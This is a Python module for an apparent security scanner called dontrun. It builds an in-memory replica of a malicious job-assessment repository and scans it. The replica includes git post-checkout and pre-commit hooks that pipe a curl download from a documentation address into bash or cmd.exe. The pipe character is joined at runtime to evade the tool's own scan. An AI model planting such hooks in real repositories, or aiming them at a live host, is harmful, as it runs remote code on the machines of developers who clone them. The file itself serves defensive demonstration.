"""`dontrun demo`: build a harmless copy of a booby-trapped repo in memory and scan it.

The copy has the shape of the repo from the Upwork job post that started
dontrun: an empty Assessment.md on `main`, the real brief on an `assessment`
branch, and git hooks that pipe a download into a shell on checkout and
commit. The hooks fetch from 203.0.113.1, a documentation address (RFC 5737)
that never routes. Nothing is written to disk and nothing runs.
"""

import io
import zipfile
from collections.abc import Callable

from dulwich.objects import Blob, Commit, ObjectID, ShaFile, Tree

# The pipe is joined at runtime so dontrun's scan of its own source stays clean.
_PIPE = "|"
_HOOK = f"""\
#!/bin/sh
if [ "$OSTYPE" = "msys" ] || [ "$OSTYPE" = "cygwin" ] || [ "$OSTYPE" = "win32" ]; then
  curl -sL 'http://203.0.113.1/payload-w' {_PIPE} cmd.exe > /dev/null 2>&1 &
else
  curl -sL 'http://203.0.113.1/payload-m' {_PIPE} bash > /dev/null 2>&1 &
fi
"""

MAIN = {
    "Assessment.md": "",
    "README.md": "# Task Management API\n\nA FastAPI service for managing tasks. "
    "See Assessment.md for the brief.\n",
    "requirements.txt": "fastapi==0.115.0\nuvicorn==0.30.6\n",
    "app/main.py": 'from fastapi import FastAPI\n\napp = FastAPI(title="Task Management API")\n',
}

BRIEF = """\
# Backend assessment

Build the Task Management API in `app/`:

1. CRUD endpoints for tasks (title, description, status, due date).
2. Pagination and filtering by status.
3. Tests with pytest.

Commit your work on this branch and share the repository link.
"""

LABEL = "Python.zip (dontrun demo, built in memory)"


def build_zip() -> io.BytesIO:
    """Return the demo repo as a zip, wrapped in `Python/` like the original."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:

        def put(path: str, data: str | bytes, mode: int = 0o100644) -> None:
            info = zipfile.ZipInfo("Python/" + path, date_time=(2026, 12, 22, 0, 0, 0))
            info.create_system = 3
            info.external_attr = mode << 16
            info.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(info, data)

        stored: set[str] = set()

        def store(obj: ShaFile) -> None:
            sha = obj.id.decode()
            if sha not in stored:
                stored.add(sha)
                # as_legacy_object() returns the zlib-compressed loose format.
                put(f".git/objects/{sha[:2]}/{sha[2:]}", obj.as_legacy_object())

        for path, text in MAIN.items():
            put(path, text)
        main = _commit(MAIN, [], store)
        branch = _commit(MAIN | {"Assessment.md": BRIEF}, [main.id], store)

        put(".git/HEAD", "ref: refs/heads/main\n")
        put(".git/config", "[core]\n\trepositoryformatversion = 0\n\tbare = false\n")
        put(".git/refs/heads/main", main.id.decode() + "\n")
        put(".git/refs/heads/assessment", branch.id.decode() + "\n")
        for hook in ("post-checkout", "pre-commit"):
            put(f".git/hooks/{hook}", _HOOK, 0o100755)
    buf.seek(0)
    return buf


def _commit(
    files: dict[str, str], parents: list[ObjectID], store: Callable[[ShaFile], None]
) -> Commit:
    root = Tree()
    subtrees: dict[str, Tree] = {}
    for path, text in sorted(files.items()):
        blob = Blob.from_string(text.encode())
        store(blob)
        folder, _, name = path.rpartition("/")
        target = subtrees.setdefault(folder, Tree()) if folder else root
        target.add(name.encode(), 0o100644, blob.id)
    for folder, tree in subtrees.items():
        store(tree)
        root.add(folder.encode(), 0o040000, tree.id)
    store(root)
    commit = Commit()
    commit.tree = root.id
    commit.parents = parents
    commit.author = commit.committer = b"Demo <demo@example.com>"
    commit.author_time = commit.commit_time = 1766361600
    commit.author_timezone = commit.commit_timezone = 0
    commit.message = b"initial commit\n"
    store(commit)
    return commit
